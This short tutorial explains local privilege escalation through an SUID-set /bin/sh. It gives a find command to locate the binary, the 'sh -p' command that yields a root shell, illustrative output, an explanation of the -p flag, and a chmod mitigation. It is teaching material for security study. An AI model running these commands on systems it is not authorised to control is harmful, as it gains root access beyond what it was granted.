# SUID PrivEsc: sh

# 1. Discovery
**Command used to find the SUID bit:**
```bash
find / -perm -4000 2>/dev/null | grep -E '/sh$'
```

Expected output:

```text
/bin/sh
```

# 2. Exploitation
the exploit command chain:

```bash
sh -p
```

command output:

NO OUTPUT! SHELL SHOULD TURN ROOT:

```bash
normalwww-datashell:/$ sh -p      <-- shell change

rootshell# whoami             <-- shell change

root

rootshell#
```

# 3. Why it works
Breaking down the command: sh -p

+ sh -> Executes the system shell (/bin/sh). Because the binary has the SUID bit set, it starts with root privileges (EUID=0).

+ -p -> The most important flag. It stands for "privileged mode". By default, sh / bash drop their elevated privileges when the real UID and effective UID do not match (which is exactly what happens with SUID). The -p flag tells the shell to keep running with EUID=0.

# 4. Mitigation (How to fix it)
Remove the SUID bit:

```bash
chmod u-s /bin/sh
```
